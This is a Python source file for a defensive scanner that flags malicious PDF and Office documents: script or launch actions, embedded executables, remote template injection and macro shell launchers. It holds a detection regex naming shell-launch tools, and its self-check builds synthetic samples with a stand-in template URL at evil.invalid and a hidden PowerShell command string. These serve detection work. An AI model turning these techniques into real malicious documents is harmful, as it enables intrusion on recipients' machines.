"""document_payload_deep_extractor.py -- Pure Python zero-dep PDF & OOXML stage-2 payload extractor.

Safely inspects PDF and OOXML (`.docx`/`.xlsx`/`.pptx`/`.docm`/`.xlsm`/`.pptm`) documents
in-memory with strict bounded stream decompression and zip-bomb guards (zero external deps,
zero hand-tuned weights, zero local PII):
  * PDF:
      - `doc.pdf.js_or_launch_action` (`medium`): `/JavaScript`, `/JS`, `/Launch`, `/OpenAction`, `/AA`.
      - `doc.pdf.embedded_executable` (`high`): raw or zlib-inflated stream containing embedded
        ELF, PE, Mach-O, or ZIP magic bytes.
  * OOXML:
      - `doc.ooxml.external_template_injection` (`high`): `TargetMode="External"` remote template
        or OLE target in `*.rels`.
      - `doc.ooxml.vba_macro_with_shell` (`high`): `vbaProject.bin` or `embeddings/*.bin`
        containing shell/PowerShell/mshta/cmd execution markers.

CLI:
    python document_payload_deep_extractor.py [<file>] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import io
import json
import re
import tempfile
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any

__all__ = [
    "SCHEMA_VERSION",
    "extract_document_payloads",
    "main",
]

SCHEMA_VERSION = "rewb.doc_payload_deep.v1"

_DEFAULT_MAX_DISK_RATIO = 0.15
_DEFAULT_MAX_MEMBER_BYTES = 4 * 1024 * 1024
_MAX_PDF_BYTES = 32 * 1024 * 1024
_MAX_STREAMS = 256
_MAX_ZIP_MEMBERS = 2048

_PDF_ACTION_RE = re.compile(rb"/(JavaScript|JS|Launch|OpenAction|AA)\b")
_PDF_STREAM_RE = re.compile(rb"stream\r?\n(.*?)\r?\nendstream", re.DOTALL)

_EXTERNAL_REL_RE = re.compile(
    rb'TargetMode\s*=\s*["\']External["\'][^>]{0,400}Target\s*=\s*["\']([^"\']+)["\']|'
    rb'Target\s*=\s*["\']([^"\']+)["\'][^>]{0,400}TargetMode\s*=\s*["\']External["\']',
    re.IGNORECASE,
)
_VBA_SHELL_RE = re.compile(
    rb"(?:powershell(?:\.exe)?|cmd(?:\.exe)?\s*/c|wscript\.shell|mshta(?:\.exe)?|"
    rb"certutil(?:\.exe)?\s+-urlcache|bitsadmin|rundll32(?:\.exe)?)",
    re.IGNORECASE,
)

_EMBEDDED_MAGICS: tuple[tuple[str, bytes], ...] = (
    ("elf", b"\x7fELF"),
    ("zip", b"PK\x03\x04"),
    ("macho_le64", b"\xcf\xfa\xed\xfe"),
    ("macho_be64", b"\xfe\xed\xfa\xcf"),
    ("macho_fat", b"\xca\xfe\xba\xbe"),
)


def _safe_basename(raw: str | Path) -> str:
    text = str(raw).replace("\\", "/").rstrip("/")
    return text.rsplit("/", 1)[-1] if "/" in text else (text or "document")


def _detect_embedded_magics(blob: bytes) -> list[str]:
    hits: list[str] = []
    for label, magic in _EMBEDDED_MAGICS:
        if magic in blob:
            hits.append(label)
    mz_pos = blob.find(b"MZ")
    if mz_pos != -1 and b"PE\x00\x00" in blob[mz_pos : mz_pos + 1024]:
        hits.append("pe")
    return sorted(set(hits))


def _bounded_zlib_inflate(raw_stream: bytes, max_bytes: int) -> bytes:
    if not raw_stream:
        return b""
    for wbits in (zlib.MAX_WBITS, -zlib.MAX_WBITS):
        try:
            dobj = zlib.decompressobj(wbits)
            return dobj.decompress(raw_stream, max_bytes)
        except zlib.error:
            continue
    return b""


def _scan_pdf_bytes(data: bytes, basename: str, max_member_bytes: int) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    action_tokens = sorted({m.group(1).decode("ascii", errors="replace") for m in _PDF_ACTION_RE.finditer(data)})
    if action_tokens:
        tok_set = set(action_tokens)
        auto_exec = bool(tok_set & {"OpenAction", "AA"}) and bool(tok_set & {"JavaScript", "JS", "Launch"})
        findings.append({
            "rule": "doc.pdf.js_or_launch_action",
            "severity": "high" if auto_exec else "medium",
            "message": f"PDF {basename} contains active script/launch action(s): {', '.join(action_tokens)}",
            "evidence": {"actions": action_tokens, "auto_exec": auto_exec},
        })

    embedded_hits: set[str] = set()
    streams_scanned = 0
    for idx, sm in enumerate(_PDF_STREAM_RE.finditer(data)):
        if idx >= _MAX_STREAMS:
            break
        streams_scanned += 1
        raw_s = sm.group(1)[:max_member_bytes]
        embedded_hits.update(_detect_embedded_magics(raw_s))
        inflated = _bounded_zlib_inflate(raw_s, max_member_bytes)
        if inflated:
            embedded_hits.update(_detect_embedded_magics(inflated))

    if embedded_hits:
        findings.append({
            "rule": "doc.pdf.embedded_executable",
            "severity": "high",
            "message": f"PDF {basename} embeds executable/archive payload(s) in stream(s): {', '.join(sorted(embedded_hits))}",
            "evidence": {"payload_types": sorted(embedded_hits), "streams_scanned": streams_scanned},
        })

    return findings, {"format": "pdf", "streams_scanned": streams_scanned, "actions": action_tokens}


def _scan_ooxml_bytes(data: bytes, basename: str, max_member_bytes: int) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    external_targets: list[str] = []
    vba_shell_tokens: set[str] = set()
    vba_members: list[str] = []
    members_scanned = 0

    with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
        for idx, info in enumerate(zf.infolist()):
            if idx >= _MAX_ZIP_MEMBERS:
                break
            norm = info.filename.replace("\\", "/")
            if ".." in norm.split("/"):
                continue
            members_scanned += 1
            if info.file_size <= 0 or info.file_size > max_member_bytes:
                continue

            low = norm.lower()
            if low.endswith(".rels"):
                raw = zf.read(info)[:max_member_bytes]
                for m in _EXTERNAL_REL_RE.finditer(raw):
                    tgt = (m.group(1) or m.group(2) or b"").decode("utf-8", errors="replace").strip()
                    if tgt:
                        external_targets.append(tgt[:160])
            elif low.endswith("vbaproject.bin") or ("/embeddings/" in low and low.endswith(".bin")):
                raw = zf.read(info)[:max_member_bytes]
                vba_members.append(_safe_basename(norm))
                for m in _VBA_SHELL_RE.finditer(raw):
                    vba_shell_tokens.add(m.group(0).decode("ascii", errors="replace").lower())

    if external_targets:
        findings.append({
            "rule": "doc.ooxml.external_template_injection",
            "severity": "high",
            "message": f"OOXML {basename} declares {len(external_targets)} external relationship target(s)",
            "evidence": {"external_targets": sorted(set(external_targets))[:8]},
        })

    if vba_shell_tokens:
        findings.append({
            "rule": "doc.ooxml.vba_macro_with_shell",
            "severity": "high",
            "message": f"OOXML {basename} VBA/OLE stream contains shell execution launcher(s)",
            "evidence": {
                "members": sorted(set(vba_members))[:8],
                "shell_tokens": sorted(vba_shell_tokens)[:12],
            },
        })

    return findings, {
        "format": "ooxml",
        "members_scanned": members_scanned,
        "external_rel_count": len(external_targets),
        "vba_member_count": len(vba_members),
    }


def _enrich_office_with_oletools(target: Path) -> list[dict[str, Any]]:
    """Optional in-process oletools enrichment for OLE2/OOXML/RTF; returns [] in CLEAN-ENV."""
    try:
        import oletools_macro_deobf  # noqa: PLC0415

        if not getattr(oletools_macro_deobf, "_HAS_OLETOOLS", False):
            return []
        doc = oletools_macro_deobf.deobfuscate_office_macros(str(target))
    except Exception:  # noqa: BLE001
        return []
    out: list[dict[str, Any]] = []
    for item in getattr(doc, "findings", ()) or ():
        rule = getattr(item, "rule", "")
        if not rule:
            continue
        out.append({
            "rule": str(rule),
            "severity": str(getattr(item, "severity", "info")),
            "message": str(getattr(item, "message", "")),
            "evidence": dict(getattr(item, "evidence", {}) or {}),
            "authority": "enrichment",
        })
    return out


def _enrich_pdf_with_qpdf(target: Path) -> list[dict[str, Any]]:
    """Optional QPDF object-graph enrichment for PDFs; returns [] when qpdf binary is absent."""
    try:
        import floss_qpdf_adapter  # noqa: PLC0415

        if not floss_qpdf_adapter.find_qpdf_binary():
            return []
        res = floss_qpdf_adapter.run_qpdf_inspect(target)
    except Exception:  # noqa: BLE001
        return []
    if not isinstance(res, dict) or not res.get("available"):
        return []
    out: list[dict[str, Any]] = []
    for item in res.get("findings") or ():
        if isinstance(item, dict) and item.get("rule"):
            row = dict(item)
            row["authority"] = "enrichment"
            out.append(row)
    return out


def extract_document_payloads(
    path: str | Path,
    *,
    max_disk_ratio: float = _DEFAULT_MAX_DISK_RATIO,
    max_member_bytes: int = _DEFAULT_MAX_MEMBER_BYTES,
) -> dict[str, Any]:
    """Inspect a PDF or Office (OOXML/OLE2/RTF) document safely and return deterministic findings."""
    started = time.perf_counter()
    target = Path(path)
    if not target.is_file():
        raise FileNotFoundError(f"document not found: {target.name}")
    if max_disk_ratio <= 0.0 or max_disk_ratio > 1.0:
        raise ValueError(f"max_disk_ratio must be in (0, 1], got {max_disk_ratio!r}")

    basename = _safe_basename(target)
    with target.open("rb") as fh:
        raw = fh.read(_MAX_PDF_BYTES)

    if b"%PDF-" in raw[:1024]:
        findings, meta = _scan_pdf_bytes(raw, basename, max_member_bytes)
        qpdf_findings = _enrich_pdf_with_qpdf(target)
        if qpdf_findings:
            findings.extend(qpdf_findings)
            meta["qpdf_enriched"] = True
    elif raw.startswith(b"PK\x03\x04"):
        findings, meta = _scan_ooxml_bytes(raw, basename, max_member_bytes)
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    elif raw.startswith(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"):
        findings, meta = [], {"format": "ole2"}
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    elif raw.lstrip()[:5] == b"{\\rtf":
        findings, meta = [], {"format": "rtf"}
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    else:
        findings, meta = [], {"format": "unknown"}

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": basename,
        "byte_size": len(raw),
        "document_meta": meta,
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _self_check() -> dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="doc_payload_sc_") as td:
        tmp = Path(td)

        # 1. Malicious PDF: /OpenAction + /JavaScript + zlib-compressed ELF payload stream
        elf_stream = zlib.compress(b"\x7fELF\x02\x01\x01" + b"\x00" * 64)
        mal_pdf = tmp / "malicious.pdf"
        mal_pdf.write_bytes(
            b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"
            b"2 0 obj\n<< /Filter /FlateDecode /Length "
            + str(len(elf_stream)).encode("ascii")
            + b" >>\nstream\n"
            + elf_stream
            + b"\nendstream\nendobj\n%%EOF\n"
        )
        pdf_res = extract_document_payloads(mal_pdf)
        pdf_rules = {f["rule"] for f in pdf_res["findings"]}

        # 2. Malicious OOXML (.docm): external template rel + vbaProject.bin with powershell launcher
        mal_docm = tmp / "malicious.docm"
        with zipfile.ZipFile(mal_docm, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "word/_rels/settings.xml.rels",
                '<?xml version="1.0"?><Relationships><Relationship Id="rId1" '
                'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                'Target="https://evil.invalid/stage2.dotm" TargetMode="External"/></Relationships>',
            )
            zf.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\x00\x00powershell.exe -nop -w hidden")
        docm_res = extract_document_payloads(mal_docm)
        docm_rules = {f["rule"] for f in docm_res["findings"]}

        # 3. Clean PDF
        clean_pdf = tmp / "clean.pdf"
        clean_pdf.write_bytes(b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n")
        clean_res = extract_document_payloads(clean_pdf)

        pii_clean = td not in json.dumps(pdf_res) and td not in json.dumps(docm_res)
        ok = (
            pdf_res["schema"] == SCHEMA_VERSION
            and {"doc.pdf.js_or_launch_action", "doc.pdf.embedded_executable"} <= pdf_rules
            and {"doc.ooxml.external_template_injection", "doc.ooxml.vba_macro_with_shell"} <= docm_rules
            and len(clean_res["findings"]) == 0
            and pii_clean
        )
        return {
            "schema": SCHEMA_VERSION,
            "pass": ok,
            "pdf_rules": sorted(pdf_rules),
            "docm_rules": sorted(docm_rules),
            "clean_findings": len(clean_res["findings"]),
            "pii_clean": pii_clean,
            "elapsed_ms": round(pdf_res["elapsed_ms"] + docm_res["elapsed_ms"], 3),
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Pure Python zero-dep PDF & OOXML stage-2 payload extractor.")
    parser.add_argument("document", nargs="?", default=None, help="Path to PDF or OOXML document")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run built-in synthetic PDF + OOXML self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2))
        return 0 if res["pass"] else 1

    if not args.document:
        parser.error("document path is required unless --self-check is passed")

    res = extract_document_payloads(args.document)
    print(json.dumps(res, indent=None if args.compact else 2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
